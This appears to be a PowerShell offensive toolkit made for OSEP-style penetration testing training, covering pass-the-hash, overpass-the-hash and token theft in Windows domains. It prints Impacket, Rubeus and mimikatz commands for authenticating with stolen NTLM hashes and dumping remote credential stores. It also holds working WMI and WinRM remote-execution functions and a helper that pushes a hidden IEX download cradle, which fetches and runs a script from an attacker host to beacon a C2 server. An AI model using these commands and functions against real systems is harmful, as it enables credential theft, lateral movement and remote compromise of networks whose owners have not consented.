<#
╔══════════════════════════════════════════════════════════════════════════════╗
║          PASS-THE-HASH TOOLKIT — PowerShell + Kali — OSEP                    ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  WHAT IS PASS-THE-HASH (PTH)?                                                ║
║  Windows NTLM authentication uses a hash of the password, not the password   ║
║  itself. If we have the NTLM hash (from SAM dump or LSASS dump), we can    ║
║  authenticate without knowing the plaintext password.                        ║
║                                                                              ║
║  WHERE DO WE GET HASHES?                                                     ║
║  - ps_mimikatz_sam.ps1 → secretsdump.py → NTLM hashes                      ║
║  - ps_mimikatz_lsass.ps1 → pypykatz → NTLM hashes                          ║
║  - Responder → NTLMv2 hashes (crack with hashcat first)                     ║
║  - secretsdump.py -just-dc → DCSync for domain hashes                       ║
║                                                                              ║
║  METHODS IN THIS FILE:                                                       ║
║  1. Impacket from Kali (BEST for PTH — wmiexec, psexec, smbexec)           ║
║  2. PowerShell WMI/WinRM with plaintext creds (when password is known)      ║
║  3. Token Manipulation (spawn process with stolen token)                     ║
║  4. Overpass-the-Hash (convert NTLM hash → Kerberos ticket)                ║
╚══════════════════════════════════════════════════════════════════════════════╝
#>

# ============================================================
# METHOD 1: IMPACKET FROM KALI (Best for NTLM Hash PTH)
# ============================================================
# PowerShell can't natively do PTH with raw NTLM hashes.
# Impacket tools CAN. Use these from Kali.

function Show-ImpacketPTH {
    param(
        [String]$Target = "10.10.10.5",
        [String]$User = "administrator",
        [String]$Domain = "CORP",
        [String]$Hash = "aad3b435b51404eeaad3b435b51404ee:5fbc3d5fec8206a30f4b6c473d68ae76"
    )
    
    Write-Host ""
    Write-Host "╔══════════════════════════════════════════════════════════╗" -ForegroundColor Cyan
    Write-Host "║  IMPACKET PTH COMMANDS (Run from Kali)                   ║" -ForegroundColor Cyan
    Write-Host "╠══════════════════════════════════════════════════════════╣" -ForegroundColor Cyan
    Write-Host "║                                                          ║" -ForegroundColor Cyan
    Write-Host "║  Hash format: LM:NTLM                                   ║" -ForegroundColor Cyan
    Write-Host "║  If you only have NTLM, use: aad3b435b51404eeaad3b435b51404ee:NTLMHASH ║" -ForegroundColor Cyan
    Write-Host "╚══════════════════════════════════════════════════════════╝" -ForegroundColor Cyan
    Write-Host ""
    
    Write-Host "# ── wmiexec.py (WMI, semi-interactive shell) ──" -ForegroundColor Yellow
    Write-Host "impacket-wmiexec -hashes $Hash $Domain/${User}@${Target}" -ForegroundColor White
    Write-Host ""
    
    Write-Host "# ── psexec.py (SMB service, SYSTEM shell) ──" -ForegroundColor Yellow
    Write-Host "impacket-psexec -hashes $Hash $Domain/${User}@${Target}" -ForegroundColor White
    Write-Host ""
    
    Write-Host "# ── smbexec.py (SMB, no file upload) ──" -ForegroundColor Yellow
    Write-Host "impacket-smbexec -hashes $Hash $Domain/${User}@${Target}" -ForegroundColor White
    Write-Host ""
    
    Write-Host "# ── atexec.py (Task Scheduler, single command) ──" -ForegroundColor Yellow
    Write-Host "impacket-atexec -hashes $Hash $Domain/${User}@${Target} 'whoami'" -ForegroundColor White
    Write-Host ""
    
    Write-Host "# ── secretsdump.py (Dump remote SAM/LSA/NTDS) ──" -ForegroundColor Yellow
    Write-Host "impacket-secretsdump -hashes $Hash $Domain/${User}@${Target}" -ForegroundColor White
    Write-Host ""
    
    Write-Host "# ── Send our Adaptix cradle via wmiexec ──" -ForegroundColor Yellow
    Write-Host "impacket-wmiexec -hashes $Hash $Domain/${User}@${Target} 'powershell -ep bypass -w hidden -c ""IEX(New-Object Net.WebClient).DownloadString(''http://192.168.45.175/ps_runner_cradle.ps1'')""'" -ForegroundColor White
    Write-Host ""
}

# ============================================================
# METHOD 2: POWERSHELL WITH PLAINTEXT CREDENTIALS
# ============================================================
# When you've cracked the hash and have the plaintext password,
# or when you find plaintext creds in files/memory.

function Invoke-PTHWmiExec {
    param(
        [Parameter(Mandatory=$true)][String]$Target,
        [Parameter(Mandatory=$true)][String]$User,      # DOMAIN\username
        [Parameter(Mandatory=$true)][String]$Password,   # Plaintext password
        [Parameter(Mandatory=$true)][String]$Command
    )
    
    Write-Host "[*] PTH via WMI (plaintext creds)" -ForegroundColor Cyan
    
    $SecPass = ConvertTo-SecureString $Password -AsPlainText -Force
    $Cred = New-Object System.Management.Automation.PSCredential($User, $SecPass)
    
    try {
        $result = Invoke-WmiMethod -ComputerName $Target -Credential $Cred `
            -Class Win32_Process -Name Create -ArgumentList $Command
        
        if ($result.ReturnValue -eq 0) {
            Write-Host "[+] Process created on $Target (PID: $($result.ProcessId))" -ForegroundColor Green
        } else {
            Write-Host "[-] Failed: Return code $($result.ReturnValue)" -ForegroundColor Red
        }
    } catch {
        Write-Host "[-] WMI Error: $_" -ForegroundColor Red
    }
}

function Invoke-PTHWinRM {
    param(
        [Parameter(Mandatory=$true)][String]$Target,
        [Parameter(Mandatory=$true)][String]$User,
        [Parameter(Mandatory=$true)][String]$Password,
        [Parameter(Mandatory=$true)][String]$Command
    )
    
    Write-Host "[*] PTH via WinRM (plaintext creds)" -ForegroundColor Cyan
    
    $SecPass = ConvertTo-SecureString $Password -AsPlainText -Force
    $Cred = New-Object System.Management.Automation.PSCredential($User, $SecPass)
    
    try {
        $output = Invoke-Command -ComputerName $Target -Credential $Cred `
            -ScriptBlock { param($c) Invoke-Expression $c } -ArgumentList $Command
        Write-Host "[+] Output:" -ForegroundColor Green
        $output
    } catch {
        Write-Host "[-] WinRM Error: $_" -ForegroundColor Red
    }
}

# Interactive PS session with credentials
function Enter-PTHSession {
    param(
        [Parameter(Mandatory=$true)][String]$Target,
        [Parameter(Mandatory=$true)][String]$User,
        [Parameter(Mandatory=$true)][String]$Password
    )
    
    $SecPass = ConvertTo-SecureString $Password -AsPlainText -Force
    $Cred = New-Object System.Management.Automation.PSCredential($User, $SecPass)
    
    Write-Host "[*] Entering interactive PS session on $Target..." -ForegroundColor Cyan
    Write-Host "[*] Type 'exit' to return" -ForegroundColor Yellow
    
    Enter-PSSession -ComputerName $Target -Credential $Cred
}

# ============================================================
# METHOD 3: TOKEN IMPERSONATION (Stolen Token)
# ============================================================
# If we have a process running as the target user, we can
# steal their token and use it to access remote resources.
# Useful after initial compromise when a target user has a session.

function Invoke-TokenSteal {
    param(
        [Parameter(Mandatory=$true)][Int]$ProcessId  # PID of target user's process
    )
    
    Write-Host "[*] Token Impersonation" -ForegroundColor Cyan
    Write-Host "[*] Note: Requires SeImpersonatePrivilege (admin/SYSTEM)" -ForegroundColor Yellow
    Write-Host ""
    Write-Host "# Via Adaptix C2:" -ForegroundColor Yellow
    Write-Host "  steal_token $ProcessId" -ForegroundColor White
    Write-Host ""
    Write-Host "# Then run commands as that user:" -ForegroundColor Yellow
    Write-Host "  shell dir \\target\C$" -ForegroundColor White
    Write-Host ""
    Write-Host "# Via PowerShell (find user sessions first):" -ForegroundColor Yellow
    Write-Host "  Get-Process -IncludeUserName | Where-Object {`$_.UserName -like '*targetuser*'}" -ForegroundColor White
}

# ============================================================
# METHOD 4: OVERPASS-THE-HASH (NTLM Hash → Kerberos Ticket)
# ============================================================
# Converts an NTLM hash into a Kerberos TGT.
# Once we have a TGT, we can use Kerberos authentication
# (which many tools support natively).
# This is useful when NTLM is disabled but Kerberos is allowed.

function Show-OverPassTheHash {
    param(
        [String]$User = "administrator",
        [String]$Domain = "corp.local",
        [String]$Hash = "5fbc3d5fec8206a30f4b6c473d68ae76",
        [String]$Target = "10.10.10.5"
    )
    
    Write-Host ""
    Write-Host "╔══════════════════════════════════════════════════════════╗" -ForegroundColor Cyan
    Write-Host "║  OVERPASS-THE-HASH (NTLM → Kerberos TGT)               ║" -ForegroundColor Cyan
    Write-Host "╚══════════════════════════════════════════════════════════╝" -ForegroundColor Cyan
    Write-Host ""
    
    Write-Host "# ── Using Rubeus (on target Windows) ──" -ForegroundColor Yellow
    Write-Host "Rubeus.exe asktgt /user:$User /domain:$Domain /rc4:$Hash /ptt" -ForegroundColor White
    Write-Host "# /ptt = Pass-The-Ticket (injects TGT into current session)" -ForegroundColor Gray
    Write-Host ""
    
    Write-Host "# ── Then access resources with Kerberos ──" -ForegroundColor Yellow
    Write-Host "dir \\$Target\C$" -ForegroundColor White
    Write-Host "Enter-PSSession -ComputerName $Target" -ForegroundColor White
    Write-Host ""
    
    Write-Host "# ── Using impacket getTGT (from Kali) ──" -ForegroundColor Yellow
    Write-Host "impacket-getTGT -hashes :$Hash $Domain/$User" -ForegroundColor White
    Write-Host "export KRB5CCNAME=${User}.ccache" -ForegroundColor White
    Write-Host "impacket-psexec -k -no-pass $Domain/${User}@${Target}" -ForegroundColor White
    Write-Host ""
    
    Write-Host "# ── Using mimikatz (if available) ──" -ForegroundColor Yellow
    Write-Host "sekurlsa::pth /user:$User /domain:$Domain /ntlm:$Hash /run:cmd.exe" -ForegroundColor White
    Write-Host ""
}

# ============================================================
# HELPER: Send Adaptix Cradle via PTH
# ============================================================
# Quick function to beacon a remote host using PTH

function Invoke-PTHBeacon {
    param(
        [Parameter(Mandatory=$true)][String]$Target,
        [Parameter(Mandatory=$true)][String]$User,
        [Parameter(Mandatory=$true)][String]$Password,
        [String]$LHOST = "192.168.45.175",
        [String]$LPORT = "80",
        [String]$Method = "WMI"  # WMI or WinRM
    )
    
    $cradle = "powershell -ep bypass -w hidden -nop -c `"IEX(New-Object Net.WebClient).DownloadString('http://${LHOST}:${LPORT}/ps_runner_cradle.ps1')`""
    
    Write-Host "[*] Sending beacon cradle to $Target via $Method" -ForegroundColor Cyan
    
    if ($Method -eq "WMI") {
        Invoke-PTHWmiExec -Target $Target -User $User -Password $Password -Command $cradle
    } else {
        Invoke-PTHWinRM -Target $Target -User $User -Password $Password -Command $cradle
    }
}

# ============================================================
# CHEAT SHEET
# ============================================================
Write-Host @"

╔══════════════════════════════════════════════════════════════╗
║          Pass-the-Hash Toolkit — Loaded                      ║
╠══════════════════════════════════════════════════════════════╣
║                                                              ║
║  WITH NTLM HASH (no plaintext):                             ║
║    Show-ImpacketPTH     — Print impacket commands for Kali   ║
║    Show-OverPassTheHash — NTLM → Kerberos TGT methods       ║
║                                                              ║
║  WITH PLAINTEXT PASSWORD:                                    ║
║    Invoke-PTHWmiExec    — WMI remote command execution       ║
║    Invoke-PTHWinRM      — WinRM remote command execution     ║
║    Enter-PTHSession     — Interactive PS remoting session     ║
║    Invoke-PTHBeacon     — Send Adaptix cradle to target      ║
║                                                              ║
║  Quick beacon:                                               ║
║    Invoke-PTHBeacon -Target 10.10.10.5 -User "CORP\admin"   ║
║      -Password "P@ss" -LHOST 192.168.45.175                 ║
╚══════════════════════════════════════════════════════════════╝

"@ -ForegroundColor Cyan
